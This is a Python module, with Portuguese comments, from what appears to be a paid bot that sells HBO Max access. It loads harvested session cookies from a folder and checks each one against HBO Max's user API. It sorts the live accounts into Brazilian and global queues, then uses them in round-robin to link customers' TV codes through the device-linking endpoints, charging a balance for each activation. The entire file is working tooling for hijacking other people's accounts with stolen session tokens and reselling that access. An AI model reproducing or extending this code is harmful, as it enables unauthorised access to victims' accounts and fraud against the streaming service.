# handlers/hbomax/cookie_engine.py

import os
import re
import json
import random
import glob
import requests
import time
import base64
import uuid
import shutil
from pathlib import Path
from datetime import datetime
from typing import Dict, Optional, Tuple, List
from threading import Lock

from database.user_manager import user_manager as um
from database.affiliate_manager import affiliate_manager as am
from database.history_manager import history_manager
from utils.notify import notify_link_generated

# ============ CONSTANTES ============
COOKIE_DIR = Path("cookiesh")
DATA_DIR = Path("data")
HBOMAX_JSON = DATA_DIR / "hbomax_cookies.json"          # 👈 Fila GLOBAL (não-BR)
HBOMAX_JSON_BR = DATA_DIR / "hbomax_cookies_br.json"    # 👈 NOVO: Fila BR
INVALID_DIR = Path("cookies_invalidos")
REMOVED_DIR = Path("cookies_removidas")
REQUEST_TIMEOUT = 30
PRICE_PER_ACTIVATION = 1.00  # Preço por ativação

# Cria diretórios
for d in [COOKIE_DIR, DATA_DIR, INVALID_DIR, REMOVED_DIR]:
    d.mkdir(parents=True, exist_ok=True)

# ============ ENDPOINTS HBO MAX ============
ENDPOINTS = {
    "amer": {
        "validate": "https://default.any-amer.prd.api.hbomax.com/authentication/linkDevice/validate",
        "connect": "https://default.any-amer.prd.api.hbomax.com/authentication/linkDevice/connect"
    },
    "emea": {
        "validate": "https://default.any-emea.prd.api.hbomax.com/authentication/linkDevice/validate",
        "connect": "https://default.any-emea.prd.api.hbomax.com/authentication/linkDevice/connect"
    },
    "latam": {
        "validate": "https://default.any-latam.prd.api.hbomax.com/authentication/linkDevice/validate",
        "connect": "https://default.any-latam.prd.api.hbomax.com/authentication/linkDevice/connect"
    },
    "apac": {
        "validate": "https://default.any-apac.prd.api.hbomax.com/authentication/linkDevice/validate",
        "connect": "https://default.any-apac.prd.api.hbomax.com/authentication/linkDevice/connect"
    }
}

COUNTRY_CODES = {
    "TR": "Turkey 🇹🇷", "US": "United States 🇺🇸", "IN": "India 🇮🇳",
    "GB": "United Kingdom 🇬🇧", "FR": "France 🇫🇷", "DE": "Germany 🇩🇪",
    "ES": "Spain 🇪🇸", "IT": "Italy 🇮🇹", "BR": "Brazil 🇧🇷",
    "MX": "Mexico 🇲🇽", "AR": "Argentina 🇦🇷", "CA": "Canada 🇨🇦",
    "AU": "Australia 🇦🇺", "JP": "Japan 🇯🇵", "KR": "South Korea 🇰🇷",
    "TH": "Thailand 🇹🇭", "PL": "Poland 🇵🇱"
}

# ============ FUNÇÕES UTILITÁRIAS ============

def safe_print(text):
    try:
        print(text)
    except UnicodeEncodeError:
        print("[Caractere não suportado]")

def decode_jwt(token: str) -> Optional[Dict]:
    """Decodifica JWT para extrair informações"""
    try:
        parts = token.split('.')
        if len(parts) >= 2:
            payload = parts[1]
            payload += '=' * (4 - len(payload) % 4)
            decoded = base64.b64decode(payload)
            return json.loads(decoded)
        return None
    except:
        return None

def extract_st_token(content: str) -> Optional[str]:
    """Extrai o token ST de um arquivo de cookie"""
    match = re.search(r'^st:\s*(eyJ[A-Za-z0-9_\-\.]+)', content, re.MULTILINE)
    if match:
        return match.group(1)
    
    match = re.search(r'st=([^;\s]+)', content)
    if match:
        token = match.group(1)
        if len(token.split('.')) == 3:
            return token
    
    match = re.search(r'(eyJ[A-Za-z0-9_\-\.]+)', content)
    if match:
        token = match.group(1)
        if len(token.split('.')) == 3:
            return token
    
    return None

def get_region_from_jwt(st_token: str) -> str:
    """Determina a região baseado no JWT"""
    decoded = decode_jwt(st_token)
    if decoded:
        subdivision = decoded.get('subdivision', '')
        if 'amer' in subdivision:
            return 'amer'
        elif 'emea' in subdivision:
            return 'emea'
        elif 'latam' in subdivision:
            return 'latam'
        elif 'apac' in subdivision:
            return 'apac'
    return 'amer'

def get_country_code_from_jwt(st_token: str) -> str:
    """Extrai o country code do JWT"""
    decoded = decode_jwt(st_token)
    if decoded:
        # Tenta várias chaves comuns
        for key in ['country', 'countryCode', 'territory', 'verifiedHomeTerritory', 'homeTerritory']:
            value = decoded.get(key, '')
            if value and len(value) == 2:
                return value.upper()
    return ''

def get_country_name(country_code):
    return COUNTRY_CODES.get(country_code, f"🌍 {country_code}")

# ============ VALIDAÇÃO DE CONTA ============

def get_user_info(st_token: str, region: str) -> Optional[Dict]:
    """Obtém informações do usuário via API"""
    url = f"https://default.beam-{region}.prd.api.hbomax.com/users/me"
    headers = {
        "accept": "*/*",
        "accept-language": "en-US,en;q=0.9",
        "content-type": "application/json",
        "cookie": f"st={st_token}",
        "origin": "https://play.hbomax.com",
        "referer": "https://play.hbomax.com/",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "x-disco-client": "WEB:10:hbomax:7.4.0",
        "x-disco-params": "realm=bolt,bid=beam,features=ar",
        "x-device-info": "hbomax/7.4.0 (desktop/desktop; Windows/10; test/test)",
    }
    
    try:
        response = requests.get(url, headers=headers, timeout=REQUEST_TIMEOUT)
        if response.status_code == 200:
            return response.json()
        return None
    except Exception as e:
        safe_print(f"Erro ao buscar info usuário: {e}")
        return None

def validate_and_get_info(st_token: str, region: str) -> Tuple[bool, str, str, str]:
    """
    Valida conta e retorna email + país + country_code.
    Retorna: (valid, email, country_display, country_code)
    """
    user_data = get_user_info(st_token, region)
    if not user_data:
        return False, None, None, None
    
    if 'data' in user_data and 'attributes' in user_data['data']:
        attrs = user_data['data']['attributes']
        email = attrs.get('username', 'Unknown')
        if email and '@' not in email:
            email = f"{email}@hbomax.com"
        
        # Pega o country code cru
        raw_country = attrs.get('verifiedHomeTerritory', '') or attrs.get('homeTerritory', '')
        country_code = raw_country.upper() if raw_country else ''
        
        # Fallback: tenta pelo JWT
        if not country_code:
            country_code = get_country_code_from_jwt(st_token)
        
        country_display = COUNTRY_CODES.get(country_code, f"🌍 {country_code}" if country_code else "Unknown")
        
        return True, email, country_display, country_code
    
    return False, None, None, None

def check_cookie_validity(cookie_content: str) -> Tuple[bool, str, str, str]:
    """Verifica se o cookie é válido"""
    st_token = extract_st_token(cookie_content)
    if not st_token:
        return False, "Token ST não encontrado", None, None
    
    decoded = decode_jwt(st_token)
    if decoded:
        exp = decoded.get('exp', 0)
        if exp:
            exp_date = datetime.fromtimestamp(exp)
            if exp_date < datetime.now():
                return False, "Token expirado", None, None
    
    region = get_region_from_jwt(st_token)
    valid, email, country, country_code = validate_and_get_info(st_token, region)
    
    if valid:
        return True, "OK", email, country
    else:
        return False, "Conta inválida ou inativa", None, None

# ============ ATIVAÇÃO TV ============

def generate_device_info():
    """Gera device info para ativação"""
    device_id = str(uuid.uuid4())
    device_info = {
        "deviceId": device_id,
        "deviceName": "Chrome",
        "deviceModel": "Windows",
        "deviceType": "BROWSER",
        "osVersion": "10.0.0",
        "appVersion": "7.4.0",
        "manufacturer": "Google",
        "screenWidth": 1920,
        "screenHeight": 1080,
        "language": "en-US",
        "timezone": "America/New_York"
    }
    return base64.b64encode(json.dumps(device_info).encode()).decode()

def activate_tv_code(st_token: str, tv_code: str, region: str) -> Tuple[bool, str]:
    """Ativa o código TV na HBO Max"""
    device_info_b64 = generate_device_info()
    client_id = f"web_{uuid.uuid4().hex[:16]}"
    
    headers = {
        "accept": "*/*",
        "content-type": "application/json",
        "cookie": f"st={st_token}",
        "origin": "https://auth.hbomax.com",
        "referer": "https://auth.hbomax.com/",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "x-disco-client": "WEB:10:hbomax:7.4.0",
        "x-disco-params": f"realm=bolt,bid=beam,features=ar,clientId={client_id}",
        "x-disco-device-info": device_info_b64,
        "x-device-info": "hbomax/7.4.0 (desktop/desktop; Windows/10; test/test)",
        "x-wbd-ace": "MjAyNi0wNi0xMVQxOTowNzo1M1p8VVMtQ0F8U0x8MVlOTg==",
        "x-wbd-device-consent": "gpc=0",
        "x-wbd-preferred-language": "en-US,en",
        "x-wbd-time-zone": "Asia/Calcutta",
        "sec-ch-ua": '"Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-site",
    }
    
    try:
        payload = {"linkingCode": tv_code}
        validate_url = ENDPOINTS[region]["validate"]
        connect_url = ENDPOINTS[region]["connect"]
        
        r1 = requests.post(validate_url, headers=headers, json=payload, timeout=REQUEST_TIMEOUT)
        
        if r1.status_code in [200, 204]:
            r2 = requests.post(connect_url, headers=headers, json=payload, timeout=REQUEST_TIMEOUT)
            if r2.status_code in [200, 204]:
                return True, "success"
            else:
                return False, "activation_failed"
        else:
            if r1.status_code == 400:
                try:
                    error_data = r1.json()
                    if 'errors' in error_data:
                        for error in error_data['errors']:
                            if error.get('code') == 'invalid.code':
                                return False, "invalid_code"
                            elif error.get('code') == 'expired.code':
                                return False, "expired_code"
                except:
                    pass
            return False, "unknown_error"
    except Exception as e:
        safe_print(f"Erro na ativação: {e}")
        return False, "exception"

# ============ COOKIE ROTATOR (DUPLA FILA) ============

class CookieRotator:
    """
    Rotator com DUAS filas:
    - 'global': contas NÃO-BR (HBOMAX_JSON)
    - 'br': contas BR (HBOMAX_JSON_BR)
    """
    def __init__(self):
        self.lock = Lock()
        
        # Duas filas separadas
        self.cookies_global = []
        self.cookies_br = []
        
        # Índices independentes
        self.current_index_global = 0
        self.current_index_br = 0
        
        # Stats
        self.stats = {
            'global': {'valid': 0, 'used': 0},
            'br': {'valid': 0, 'used': 0},
        }
        
        self.load_cookies()
    
    def load_cookies(self):
        """Carrega os dois arquivos JSON"""
        # Fila GLOBAL
        try:
            if HBOMAX_JSON.exists():
                with open(HBOMAX_JSON, 'r', encoding='utf-8') as f:
                    data = json.load(f)
                    self.cookies_global = data.get('cookies', [])
                    self.current_index_global = data.get('current_index', 0)
                    self.stats['global']['valid'] = len(self.cookies_global)
                    safe_print(f"📊 Carregados {len(self.cookies_global)} cookies HBO Max (Global)")
            else:
                self.cookies_global = []
                safe_print("📊 Nenhum cookie HBO Max (Global) carregado")
        except Exception as e:
            safe_print(f"Erro ao carregar cookies HBO Max (Global): {e}")
            self.cookies_global = []
        
        # Fila BR
        try:
            if HBOMAX_JSON_BR.exists():
                with open(HBOMAX_JSON_BR, 'r', encoding='utf-8') as f:
                    data = json.load(f)
                    self.cookies_br = data.get('cookies', [])
                    self.current_index_br = data.get('current_index', 0)
                    self.stats['br']['valid'] = len(self.cookies_br)
                    safe_print(f"📊 Carregados {len(self.cookies_br)} cookies HBO Max (BR)")
            else:
                self.cookies_br = []
                safe_print("📊 Nenhum cookie HBO Max (BR) carregado")
        except Exception as e:
            safe_print(f"Erro ao carregar cookies HBO Max (BR): {e}")
            self.cookies_br = []
        
        # 👇 Migração automática: move contas BR do JSON global para o BR
        self.migrate_br_cookies()
    
    def migrate_br_cookies(self):
        """Move contas BR do JSON global para o JSON BR (só na primeira vez)"""
        br_from_global = []
        non_br_global = []
        
        for c in self.cookies_global:
            country = c.get('country_code', '').upper()
            country_display = c.get('country', '')
            
            is_br = (country == 'BR') or ('Brazil' in country_display and '🇧🇷' in country_display)
            
            if is_br:
                # Evita duplicatas no JSON BR
                existing_names = {x.get('name') for x in self.cookies_br}
                if c.get('name') not in existing_names:
                    br_from_global.append(c)
            else:
                non_br_global.append(c)
        
        if br_from_global:
            safe_print(f"🔀 Migrando {len(br_from_global)} contas BR do JSON global para o JSON BR...")
            self.cookies_br.extend(br_from_global)
            self.cookies_global = non_br_global
            
            self.stats['global']['valid'] = len(self.cookies_global)
            self.stats['br']['valid'] = len(self.cookies_br)
            
            self.save_global()
            self.save_br()
            safe_print(f"   ✅ Migração concluída: {self.stats['global']['valid']} Global, {self.stats['br']['valid']} BR")
    
    def save_global(self):
        """Salva o JSON global"""
        try:
            data_to_save = []
            for c in self.cookies_global:
                c_copy = c.copy()
                c_copy.pop('content', None)
                data_to_save.append(c_copy)
            
            with open(HBOMAX_JSON, 'w', encoding='utf-8') as f:
                json.dump({
                    'cookies': data_to_save,
                    'current_index': self.current_index_global,
                    'last_update': datetime.now().isoformat()
                }, f, indent=2, ensure_ascii=False)
        except Exception as e:
            safe_print(f"Erro ao salvar cookies HBO Max (Global): {e}")
    
    def save_br(self):
        """Salva o JSON BR"""
        try:
            data_to_save = []
            for c in self.cookies_br:
                c_copy = c.copy()
                c_copy.pop('content', None)
                data_to_save.append(c_copy)
            
            with open(HBOMAX_JSON_BR, 'w', encoding='utf-8') as f:
                json.dump({
                    'cookies': data_to_save,
                    'current_index': self.current_index_br,
                    'last_update': datetime.now().isoformat()
                }, f, indent=2, ensure_ascii=False)
        except Exception as e:
            safe_print(f"Erro ao salvar cookies HBO Max (BR): {e}")
    
    def save_cookies(self):
        """Salva ambos os arquivos"""
        self.save_global()
        self.save_br()
    
    def add_valid_cookie(self, cookie_file, st_token, email, country, country_code='', account_info=None):
        """
        Adiciona um cookie válido ao arquivo correto (BR vs Global)
        """
        with self.lock:
            # Verifica duplicatas em ambas as filas
            for existing in self.cookies_global + self.cookies_br:
                if existing.get('file') == str(cookie_file):
                    return
            
            is_br = (country_code.upper() == 'BR') or ('Brazil' in country and '🇧🇷' in country)
            
            cookie_data = {
                'file': str(cookie_file),
                'name': cookie_file.name,
                'st_token': st_token[:20] + '...',
                'email': email,
                'country': country,
                'country_code': country_code.upper() if country_code else '',
                'first_seen': datetime.now().isoformat(),
                'times_used': 0,
                'last_used': None,
                'region': get_region_from_jwt(st_token),
            }
            
            if is_br:
                self.cookies_br.append(cookie_data)
                self.stats['br']['valid'] = len(self.cookies_br)
                self.save_br()
            else:
                self.cookies_global.append(cookie_data)
                self.stats['global']['valid'] = len(self.cookies_global)
                self.save_global()
    
    def _get_next(self, cookies_list, current_index, save_func):
        """Helper: pega próximo da fila com Round-Robin"""
        if not cookies_list:
            return None, current_index
        
        # Remove cookies que não existem mais
        valid_cookies = [c for c in cookies_list if Path(c['file']).exists()]
        
        if len(valid_cookies) != len(cookies_list):
            cookies_list = valid_cookies
            save_func()
        
        if not cookies_list:
            return None, 0
        
        idx = current_index
        if idx >= len(cookies_list):
            idx = 0
        
        chosen = cookies_list[idx]
        current_index = (idx + 1) % len(cookies_list)
        
        chosen['times_used'] = chosen.get('times_used', 0) + 1
        chosen['last_used'] = datetime.now().isoformat()
        
        return chosen, current_index
    
    def get_next_cookie(self, mode='global'):
        """
        Busca a PRÓXIMA conta.
        mode='global' → fila não-BR
        mode='br'     → fila BR
        """
        with self.lock:
            if mode == 'br':
                chosen, self.current_index_br = self._get_next(
                    self.cookies_br, self.current_index_br, self.save_br
                )
                if chosen:
                    self.cookies_br = [c for c in self.cookies_br if Path(c['file']).exists()]
                    self.stats['br']['valid'] = len(self.cookies_br)
                    self.stats['br']['used'] += 1
                    self.save_br()
                return chosen
            else:
                chosen, self.current_index_global = self._get_next(
                    self.cookies_global, self.current_index_global, self.save_global
                )
                if chosen:
                    self.cookies_global = [c for c in self.cookies_global if Path(c['file']).exists()]
                    self.stats['global']['valid'] = len(self.cookies_global)
                    self.stats['global']['used'] += 1
                    self.save_global()
                return chosen
    
    def get_next_cookie_preview(self, mode='global'):
        """Mostra a PRÓXIMA conta sem consumir"""
        if mode == 'br':
            cookies = self.cookies_br
            idx = self.current_index_br
        else:
            cookies = self.cookies_global
            idx = self.current_index_global
        
        if not cookies:
            return None
        
        if idx >= len(cookies):
            idx = 0
        
        return cookies[idx]
    
    def remove_cookie(self, cookie_name):
        """Remove um cookie de ambas as filas"""
        with self.lock:
            # Fila global
            removed_global = False
            self.cookies_global = [c for c in self.cookies_global if c['name'] != cookie_name]
            if len(self.cookies_global) != self.stats['global']['valid']:
                self.stats['global']['valid'] = len(self.cookies_global)
                removed_global = True
            if removed_global:
                self.save_global()
            
            # Fila BR
            removed_br = False
            self.cookies_br = [c for c in self.cookies_br if c['name'] != cookie_name]
            if len(self.cookies_br) != self.stats['br']['valid']:
                self.stats['br']['valid'] = len(self.cookies_br)
                removed_br = True
            if removed_br:
                self.save_br()
    
    def get_stats(self):
        """Retorna estatísticas das duas filas"""
        return {
            'total_valid': self.stats['global']['valid'] + self.stats['br']['valid'],
            'global': {
                'valid': self.stats['global']['valid'],
                'used': self.stats['global']['used'],
                'current_index': self.current_index_global,
                'next_cookie': self.get_next_cookie_preview('global'),
            },
            'br': {
                'valid': self.stats['br']['valid'],
                'used': self.stats['br']['used'],
                'current_index': self.current_index_br,
                'next_cookie': self.get_next_cookie_preview('br'),
            },
            # Compatibilidade com código antigo
            'used': self.stats['global']['used'] + self.stats['br']['used'],
            'current_index': self.current_index_global,
            'next_cookie': self.get_next_cookie_preview('global'),
        }

# ============ CRIAÇÃO DA INSTÂNCIA ============

try:
    cookie_rotator = CookieRotator()
    safe_print("✅ HBO CookieRotator (Global + BR) inicializado com sucesso!")
except Exception as e:
    safe_print(f"❌ Erro ao inicializar HBO CookieRotator: {e}")
    cookie_rotator = None

# ============ FUNÇÕES DE ARQUIVO ============

def get_cookie_files():
    if not COOKIE_DIR.exists():
        return []
    return [f for f in COOKIE_DIR.iterdir() if f.is_file() and f.suffix in ['.txt', '.json']]

def read_cookie_file(file_path):
    try:
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()
            st_token = extract_st_token(content)
            if st_token:
                return st_token, content
            return None, "Token ST não encontrado"
    except Exception as e:
        return None, str(e)

def remove_invalid_cookie(cookie_file, reason):
    try:
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        safe_reason = re.sub(r'[^a-zA-Z0-9]', '_', reason)[:30]
        new_name = f"{timestamp}_{safe_reason}_{cookie_file.name}"
        destino = REMOVED_DIR / new_name
        shutil.move(str(cookie_file), str(destino))
        if cookie_rotator:
            cookie_rotator.remove_cookie(cookie_file.name)
        return True
    except Exception:
        try:
            cookie_file.unlink()
        except:
            pass
        return False

# ============ SCAN DE COOKIES ============

def scan_and_update_valid_cookies():
    """Escaneia a pasta de cookies e atualiza o sistema"""
    safe_print("🔍 Scan iniciado: verificando contas HBO Max...")
    cookie_files = get_cookie_files()
    safe_print(f"📁 Encontrados {len(cookie_files)} arquivos")
    
    stats = {'valid': 0, 'valid_br': 0, 'invalid': 0, 'expired': 0}
    
    for cookie_file in cookie_files:
        if not cookie_rotator:
            break
        
        # Verifica se já existe em qualquer fila
        existing = next((c for c in cookie_rotator.cookies_global + cookie_rotator.cookies_br 
                        if c['name'] == cookie_file.name), None)
        if existing:
            continue
        
        st_token, error = read_cookie_file(cookie_file)
        if not st_token:
            safe_print(f"❌ Erro ao ler {cookie_file.name}: {error}")
            remove_invalid_cookie(cookie_file, error)
            stats['invalid'] += 1
            continue
        
        # Verifica expiração
        decoded = decode_jwt(st_token)
        if decoded:
            exp = decoded.get('exp', 0)
            if exp:
                exp_date = datetime.fromtimestamp(exp)
                if exp_date < datetime.now():
                    safe_print(f"⏰ Token expirado: {cookie_file.name}")
                    remove_invalid_cookie(cookie_file, "Token expirado")
                    stats['expired'] += 1
                    continue
        
        region = get_region_from_jwt(st_token)
        valid, email, country, country_code = validate_and_get_info(st_token, region)
        
        if valid:
            cookie_rotator.add_valid_cookie(
                cookie_file, st_token, email, country, country_code
            )
            if country_code.upper() == 'BR':
                stats['valid_br'] += 1
                safe_print(f"✅ Conta BR válida: {cookie_file.name} - {email} | {country}")
            else:
                stats['valid'] += 1
                safe_print(f"✅ Conta Global válida: {cookie_file.name} - {email} | {country}")
        else:
            safe_print(f"❌ Conta inválida: {cookie_file.name}")
            remove_invalid_cookie(cookie_file, "Conta inválida")
            stats['invalid'] += 1
    
    if cookie_rotator:
        rotator_stats = cookie_rotator.get_stats()
        safe_print(f"📊 Scan finalizado:")
        safe_print(f"   🌍 Global: {rotator_stats['global']['valid']} contas")
        safe_print(f"   🇧🇷 BR: {rotator_stats['br']['valid']} contas")
        safe_print(f"   ✅ Total válidas: {rotator_stats['total_valid']}")
        safe_print(f"   ├─ Global: {stats['valid']} | BR: {stats['valid_br']}")
        safe_print(f"   ❌ Inválidas: {stats['invalid']} | ⏰ Expiradas: {stats['expired']}")

# ============ FUNÇÃO PRINCIPAL DE ATIVAÇÃO ============

def activate_hbo_account(tv_code: str, user_id: int, mode: str = 'global') -> Dict:
    """
    Função principal para ativar HBO Max.
    
    Args:
        tv_code: Código TV de 6 dígitos
        user_id: ID do usuário
        mode: 'global' (fila não-BR) ou 'br' (fila BR)
    """
    try:
        # 1. Verifica saldo
        user = um.get_user(user_id)
        if not user:
            return {"error": "Usuário não encontrado"}
        
        balance = user.get('balance', 0)
        if balance < PRICE_PER_ACTIVATION:
            return {"error": "insufficient", "balance": balance, "price": PRICE_PER_ACTIVATION}
        
        # 2. Busca próxima conta na fila correta
        if not cookie_rotator:
            return {"error": "Sistema não inicializado"}
        
        selected = cookie_rotator.get_next_cookie(mode=mode)
        if not selected:
            if mode == 'br':
                return {"error": "Nenhuma conta BR disponível"}
            else:
                return {"error": "Nenhuma conta disponível"}
        
        cookie_file = Path(selected['file'])
        if not cookie_file.exists():
            cookie_rotator.remove_cookie(selected['name'])
            return {"error": "Arquivo de cookie não encontrado"}
        
        # 3. Lê e valida o cookie
        st_token, content = read_cookie_file(cookie_file)
        if not st_token:
            cookie_rotator.remove_cookie(selected['name'])
            return {"error": "Token ST não encontrado"}
        
        region = get_region_from_jwt(st_token)
        
        # 4. Verifica se a conta ainda está ativa
        valid, email, country, country_code = validate_and_get_info(st_token, region)
        if not valid:
            cookie_rotator.remove_cookie(selected['name'])
            return {"error": "Conta inativa ou inválida"}
        
        # 👇 Dupla checagem: se modo='br', confirma que é BR
        if mode == 'br' and country_code.upper() != 'BR':
            cookie_rotator.remove_cookie(selected['name'])
            return {"error": "Conta não é BR (movida)"}
        
        # 5. Ativa o código TV
        success, status = activate_tv_code(st_token, tv_code, region)
        
        if success:
            # 6. Debita saldo
            if um.remove_balance(user_id, PRICE_PER_ACTIVATION):
                um.save_users()
            else:
                return {"error": "Falha ao debitar saldo"}
            
            # 7. Registra histórico
            history_manager.add_hbo_activation(
                user_id,
                email,
                country,
                tv_code,
                datetime.now().isoformat()
            )
            
            # 8. Retorna sucesso
            return {
                "success": True,
                "email": email,
                "country": country,
                "country_code": country_code,
                "region": region.upper(),
                "cookie_name": selected['name'],
                "amount": PRICE_PER_ACTIVATION,
                "balance": um.get_user(user_id).get('balance', 0),
                "mode": mode,
            }
        else:
            return {"error": status}
            
    except Exception as e:
        return {"error": f"Erro: {str(e)}"}

# ============ BACKGROUND CHECKER ============

def start_background_checker():
    """Inicia verificação de cookies em segundo plano"""
    import threading
    import time
    
    def background_checker():
        time.sleep(3)
        try:
            safe_print("🔄 Iniciando verificação de contas HBO Max em segundo plano...")
            scan_and_update_valid_cookies()
            if cookie_rotator:
                stats = cookie_rotator.get_stats()
                safe_print(f"✅ Verificação concluída:")
                safe_print(f"   🌍 Global: {stats['global']['valid']} contas")
                safe_print(f"   🇧🇷 BR: {stats['br']['valid']} contas")
        except Exception as e:
            safe_print(f"❌ Erro na verificação: {e}")
    
    thread = threading.Thread(target=background_checker, daemon=True)
    thread.start()

start_background_checker()